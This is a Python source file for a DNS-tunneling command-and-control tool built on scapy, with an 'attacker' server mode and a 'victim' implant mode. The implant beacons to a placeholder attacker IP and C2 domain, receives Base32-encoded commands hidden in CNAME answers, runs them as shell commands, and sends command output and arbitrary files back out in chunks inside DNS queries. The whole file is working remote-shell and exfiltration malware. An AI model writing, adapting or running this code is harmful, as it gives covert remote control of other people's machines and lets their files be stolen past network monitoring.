from scapy.all import *
from scapy.layers.inet import *
from scapy.layers.dns import DNS, DNSQR, DNSRR
from enum import Enum
import base64
import os
import subprocess
import sys
import time


# constants
class Commands(Enum):
    BEACON = 1
    COMMAND = 2
    FILE_TRANSFER = 3


# configuration
DNS_SERVER = "DOMAIN_ADDRESS"  # C2 domain
ATTACKER_IP = "IP_ADDRESS"  # Public IP of attacker
CHUNK_SIZE = 200
BEACON_DELAY = 20


class Attacker:
    def __init__(self):
        self.file_buffer = b''
        self.current_transfer = None
        print(f"C2 Server listening for DNS queries to {DNS_SERVER}")

    def start_listener(self):
        print("Starting DNS listener")
        while True:
            print("Waiting for DNS packets...")
            pkts = sniff(filter="udp port 53", count=1, timeout=30)
            if pkts:
                print(f"Received packet from: {pkts[0][IP].src if pkts[0].haslayer(IP) else 'unknown'}")
                self.handle_packet(pkts[0])
            else:
                print("Timeout, no packets received.")

    def handle_packet(self, pkt):
        if not pkt.haslayer(DNS) or not pkt.haslayer(IP):
            print("Packet missing DNS or IP layer")
            return

        query = pkt[DNS].qd.qname.decode()
        src_ip = pkt[IP].src
        print(f"Processing query from {src_ip}: {query}")
        
        # beacon
        if "beacon." in query:
            self.handle_beacon(pkt)
        
        # terminal output
        elif "output." in query and not query.startswith("ack."):
            self.handle_output(pkt)
        
        # file transfer
        elif "filechunk." in query:
            self.handle_file_chunk(pkt)
        
        # ack response
        elif "ack." in query:
            print(f"ACK received from {src_ip}")
        else:
            print(f"Unrecognized query: {query}")

    def handle_beacon(self, pkt):
        command = input("\n# Enter command or 'download <file>': ")
        encoded_cmd = base64.b32encode(command.encode()).decode().upper()
        
        response_domain = f"{encoded_cmd}.cmd.{DNS_SERVER}"
        
        response = (
            IP(dst=pkt[IP].src)/
            UDP(dport=pkt[UDP].sport)/
            DNS(
                id=pkt[DNS].id,
                qr=1,
                aa=1,
                qd=pkt[DNS].qd,
                an=DNSRR(
                    rrname=pkt[DNS].qd.qname,
                    type="CNAME",
                    rdata=response_domain,
                    ttl=300
                )
            )
        )
        send(response, verbose=0)

    def handle_output(self, pkt):
        full_query = pkt[DNS].qd.qname.decode()
        encoded = full_query.split('.')[0]
        try:
            decoded_bytes = base64.b32decode(encoded.upper())
            output = decoded_bytes.decode()
            print(f"\nVictim output received: {output}")
        except Exception as e:
            print(f"Failed to decode output '{encoded}': {e}")

    def handle_file_chunk(self, pkt):
        # Extract chunk info from subdomain
        full_query = pkt[DNS].qd.qname.decode()
        
        parts = full_query.split('.')
        
        # Extract chunk_id and chunk_data correctly
        chunk_info = parts[0]
        chunk_data = parts[1]
        
        # Extract sequence info
        seq_info = chunk_info.split('-')
        if len(seq_info) >= 2:
            chunk_seq = int(seq_info[0])
            total_chunks = int(seq_info[1])
        else:
            chunk_seq = 0
            total_chunks = 1
        
        print(f"Processing file chunk - Seq: {chunk_seq}/{total_chunks}, Data length: {len(chunk_data)}")
        
        # Initialize new transfer
        transfer_key = "current_file"
        if not self.current_transfer:
            print(f"Starting new file transfer with {total_chunks} chunks")
            self.current_transfer = {
                'id': transfer_key,
                'data': b'',
                'chunks': {},
                'total_chunks': total_chunks
            }
        
        try:
            # Handle Base32 padding
            padded_chunk_data = chunk_data.upper()
            missing_padding = len(padded_chunk_data) % 8
            if missing_padding:
                padded_chunk_data += '=' * (8 - missing_padding)
            
            print(f"Decoding chunk with padding: {padded_chunk_data}")
            decoded_chunk = base64.b32decode(padded_chunk_data)
            
            # Store chunk preventing duplicates
            if chunk_seq not in self.current_transfer['chunks']:
                self.current_transfer['chunks'][chunk_seq] = decoded_chunk
                print(f"Stored chunk {chunk_seq}, size: {len(decoded_chunk)} bytes")
            else:
                print(f"Chunk {chunk_seq} already received, skipping")
            
            # Update total data
            self.reassemble_file()
            
            print(f"Received: {len(self.current_transfer['data'])} bytes")
            
            # Send A record as ACK
            print(f"Sending ACK for chunk {chunk_seq}")
            response = (
                IP(dst=pkt[IP].src)/
                UDP(dport=pkt[UDP].sport)/
                DNS(
                    id=pkt[DNS].id,
                    qr=1,
                    aa=1,
                    qd=pkt[DNS].qd,
                    an=DNSRR(
                        rrname=pkt[DNS].qd.qname,
                        type="A",
                        rdata="127.0.0.1",
                        ttl=300
                    )
                )
            )
            send(response, verbose=0)
            print(f"ACK sent for chunk {chunk_seq}")
            
            # Check if transfer is complete
            if len(self.current_transfer['chunks']) == self.current_transfer['total_chunks']:
                filename = f"transferred_file_{int(time.time())}"
                print(f"File transfer complete, saving to {filename}")
                with open(filename, "wb") as f:
                    f.write(self.current_transfer['data'])
                print(f"File saved: {filename} ({len(self.current_transfer['data'])} bytes)")
                self.current_transfer = None

        except Exception as e:
            print(f"File transfer error: {e}")
            import traceback
            traceback.print_exc()

    def reassemble_file(self):
        if not self.current_transfer:
            return
            
        # Sort chunks by sequence number
        sorted_chunks = sorted(self.current_transfer['chunks'].items())
        
        # Build complete data
        data_parts = []
        for seq, chunk_data in sorted_chunks:
            data_parts.append(chunk_data)
        
        self.current_transfer['data'] = b''.join(data_parts)


class Victim:
    def __init__(self):
        print("Agent started - DNS tunneling C2")

    def beacon(self):
        beacon_domain = f"beacon.{DNS_SERVER}"
        print(f"Sending beacon to {beacon_domain}")
        query = (
            IP(dst=ATTACKER_IP)/
            UDP()/
            DNS(
                rd=1,
                qd=DNSQR(qname=beacon_domain, qtype="A")
            )
        )
        send(query, verbose=0)

    def wait_command(self):
        # Wait for server command
        print(f"Waiting for command from C2 server ({ATTACKER_IP})...")
        pkts = sniff(filter=f"udp and host {ATTACKER_IP} and port 53", count=5, timeout=BEACON_DELAY*2)
        if not pkts:
            print("No response received within timeout")
            return None
        
        # Look in all packets for valid CNAME response
        for pkt in pkts:
            if not pkt.haslayer(DNS):
                continue
                
            response = pkt[DNS]
            
            # Only process responses with answer records
            if response.qr == 1 and response.ancount > 0 and response.an and response.an.type == 5:
                cname_data = response.an.rdata.decode()
                print(f"Received CNAME response: {cname_data}")
                if ".cmd." in cname_data:
                    encoded_cmd = cname_data.split('.')[0]
                    try:
                        decoded_bytes = base64.b32decode(encoded_cmd.upper())
                        command = decoded_bytes.decode()
                        return command
                    except Exception as e:
                        print(f"Failed to decode command '{encoded_cmd}': {e}")
        
        print("No valid CNAME command response found")
        return None

    def execute_command(self, cmd):
        # Execute command and send output
        print(f"Executing command: '{cmd}'")
        try:
            if cmd.startswith("download "):
                _, filepath = cmd.split(maxsplit=1)
                print(f"Starting file download: {filepath}")
                self.send_file(filepath)
            else:
                print(f"Running shell command...")
                output = subprocess.getoutput(cmd)
                
                encoded = base64.b32encode(output.encode()).decode().upper()
                
                # Split across multiple queries if needed
                chunks = [encoded[i:i+50] for i in range(0, len(encoded), 50)]
                print(f"Sending output in {len(chunks)} chunks")
                
                for i, chunk in enumerate(chunks):
                    print(f"Sending chunk {i+1}/{len(chunks)}: {chunk}")
                    query = (
                        IP(dst=ATTACKER_IP)/
                        UDP()/
                        DNS(
                            rd=1,
                            qd=DNSQR(qname=f"{chunk}.output.{DNS_SERVER}", qtype="TXT")
                        )
                    )
                    send(query, verbose=0)
                print(f"All output chunks sent for command: '{cmd}'")
                
        except Exception as e:
            error_msg = f"Error executing '{cmd}': {str(e)}"
            print(f"Command execution failed: {error_msg}")
            encoded = base64.b32encode(error_msg.encode()).decode().upper()
            query = (
                IP(dst=ATTACKER_IP)/
                UDP()/
                DNS(
                    rd=1,
                    qd=DNSQR(qname=f"{encoded}.output.{DNS_SERVER}", qtype="TXT")
                )
            )
            send(query, verbose=0)
            print(f"Error message sent")

    def send_file(self, filepath):
        print(f"Starting file transfer: {filepath}")
        try:
            if not os.path.exists(filepath):
                error_msg = f"File not found: {filepath}"
                print(f"Error: {error_msg}")
                self.send_error(error_msg)
                return
                
            with open(filepath, "rb") as f:
                data = f.read()
            
            # Encode entire file to Base32
            encoded_data = base64.b32encode(data).decode('utf-8').upper()
            
            # Fixed chunks size that works with Base32
            base32_chunk_size = 48
            chunks = [encoded_data[i:i+base32_chunk_size] for i in range(0, len(encoded_data), base32_chunk_size)]
            total_chunks = len(chunks)
            
            print(f"Sending file in {total_chunks} chunks")
            
            for i, chunk in enumerate(chunks):
                # Create sequence id
                chunk_id = f"{i}-{total_chunks}"
                print(f"Sending file chunk {i+1}/{total_chunks}: {chunk_id}")
                
                query_domain = f"{chunk_id}.{chunk}.filechunk.{DNS_SERVER}"
                
                query = (
                    IP(dst=ATTACKER_IP)/
                    UDP()/
                    DNS(
                        rd=1,
                        qd=DNSQR(qname=query_domain, qtype="A")
                    )
                )
                send(query, verbose=0)
                print(f"File chunk {i+1} sent, waiting for ACK...")
                
                # Wait for ACK
                ack = sniff(filter=f"udp and host {ATTACKER_IP} and port 53", timeout=10, count=1)
                if not ack:
                    print("No ACK received, retrying...")
                    send(query, verbose=0)  # Resend once
                    ack = sniff(filter=f"udp and host {ATTACKER_IP} and port 53", timeout=10, count=1)
                    if not ack:
                        print("Still no ACK received, aborting transfer")
                        break
                else:
                    print(f"ACK received for chunk {i+1}")
                
            print(f"File transfer complete: {filepath}")
        except Exception as e:
            error_msg = f"File transfer failed: {str(e)}"
            print(f"Error: {error_msg}")
            self.send_error(error_msg)

    def send_error(self, error_msg):
        # Send error message
        encoded = base64.b32encode(error_msg.encode()).decode().upper()
        query = (
            IP(dst=ATTACKER_IP)/
            UDP()/
            DNS(
                rd=1,
                qd=DNSQR(qname=f"{encoded}.error.{DNS_SERVER}", qtype="TXT")
            )
        )
        send(query, verbose=0)
        print(f"Error: {error_msg}")



def main():
    if len(sys.argv) < 2:
        print(f"Usage: {sys.argv[0]} [attacker|victim]")
        sys.exit(1)
    
    role = sys.argv[1].lower()
    print(f"Starting as {role}")
    
    if role == "attacker":
        print("Initializing C2 server process...")
        attacker = Attacker()
        attacker.start_listener()
    elif role == "victim":
        print("Initializing victim process...")
        victim = Victim()
        while True:
            print(f"\nSending beacon")
            victim.beacon()
            print("Waiting for command...")
            cmd = victim.wait_command()
            if cmd:
                print(f"Command received, executing")
                victim.execute_command(cmd)
            else:
                print("No command received")
            print(f"Sleeping for {BEACON_DELAY} seconds...")
            time.sleep(BEACON_DELAY)
    else:
        print("Invalid usage. Use 'attacker' or 'victim'")

if __name__ == "__main__":
    main()